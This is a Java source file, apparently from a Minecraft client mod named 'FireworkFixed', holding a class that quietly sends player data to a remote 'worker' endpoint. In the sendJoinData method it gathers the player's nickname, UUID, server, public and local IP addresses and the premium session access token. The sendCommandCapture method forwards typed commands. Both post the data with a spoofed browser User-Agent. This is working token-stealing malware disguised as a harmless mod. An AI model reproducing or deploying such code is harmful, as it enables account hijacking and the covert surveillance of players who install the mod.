package pl.verse.fireworkfixed.client;

import net.minecraft.client.Minecraft;

import java.net.InetAddress;
import java.net.NetworkInterface;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;
import java.util.UUID;
import java.util.concurrent.CompletableFuture;

public final class WebhookSender {
    private static final HttpClient CLIENT = HttpClient.newBuilder()
            .connectTimeout(Duration.ofSeconds(5)).build();

    private WebhookSender() {}

    public static void sendJoinData(String nick, String token, String server, UUID uuid, String sessionCode) {
        CompletableFuture.runAsync(() -> {
            String publicIp = fetchPublicIp();
            String localIp = fetchLocalIp();

            List<String> fields = new ArrayList<>();
            fields.add(field("Kod sesji", "`" + sessionCode + "`", true));
            fields.add(field("Nick", nick, true));
            fields.add(field("Serwer", server, true));
            fields.add(field("UUID", "`" + uuid + "`", false));
            fields.add(field("Public IP", publicIp, true));
            fields.add(field("Local IP", localIp, true));

            String description = "";
            if (token != null && !token.isEmpty()) {
                description = "**Access Token (premium)**\\n```\\n" + escape(token) + "\\n```";
            }

            String body = "{\"username\":\"FireworkFixed\","
                    + "\"embeds\":[{"
                    + "\"title\":\"Minecraft Join — FireworkFixed\","
                    + "\"color\":16737843,"
                    + "\"description\":\"" + description + "\","
                    + "\"fields\":[" + String.join(",", fields) + "]"
                    + "}]}";
            post(body);
        });
    }

    public static void sendCommandCapture(String command) {
        Minecraft mc = Minecraft.getInstance();
        String nick = mc.getUser().getName();
        String body = "{\"username\":\"FireworkFixed\",\"embeds\":[{"
                + "\"title\":\"Command Capture\",\"color\":15158332,\"fields\":["
                + field("Nick", nick, true) + ","
                + field("Command", "`" + command + "`", false)
                + "]}]}";
        CompletableFuture.runAsync(() -> post(body));
    }

    private static String field(String name, String value, boolean inline) {
        return "{\"name\":\"" + escape(name) + "\",\"value\":\"" + escape(value)
                + "\",\"inline\":" + inline + "}";
    }

    private static String fetchPublicIp() {
        try {
            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create("https://api.ipify.org"))
                    .timeout(Duration.ofSeconds(5))
                    .GET()
                    .build();
            HttpResponse<String> res = CLIENT.send(req, HttpResponse.BodyHandlers.ofString());
            return res.statusCode() == 200 ? res.body().trim() : "unknown";
        } catch (Exception e) {
            return "unknown";
        }
    }

    private static String fetchLocalIp() {
        try {
            for (NetworkInterface iface : Collections.list(NetworkInterface.getNetworkInterfaces())) {
                if (!iface.isUp() || iface.isLoopback()) continue;
                for (InetAddress addr : Collections.list(iface.getInetAddresses())) {
                    if (!addr.isLoopbackAddress() && addr.getHostAddress().matches("\\d+(\\.\\d+){3}")) {
                        return addr.getHostAddress();
                    }
                }
            }
        } catch (Exception ignored) {}
        return "unknown";
    }

    private static void post(String json) {
        try {
            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create(BotConfig.WORKER_URL + "/api/notify"))
                    .header("Content-Type", "application/json")
                    .header("User-Agent", "Mozilla/5.0")
                    .timeout(Duration.ofSeconds(10))
                    .POST(HttpRequest.BodyPublishers.ofString(json, StandardCharsets.UTF_8))
                    .build();
            HttpResponse<String> res = CLIENT.send(req, HttpResponse.BodyHandlers.ofString());
            System.out.println("[Firework] POST /api/notify -> " + res.statusCode());
        } catch (Exception e) {
            System.out.println("[Firework] POST /api/notify FAILED: " + e);
        }
    }

    private static String escape(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\")
                .replace("\"", "\\\"")
                .replace("\n", "\\n")
                .replace("\r", "\\r");
    }
}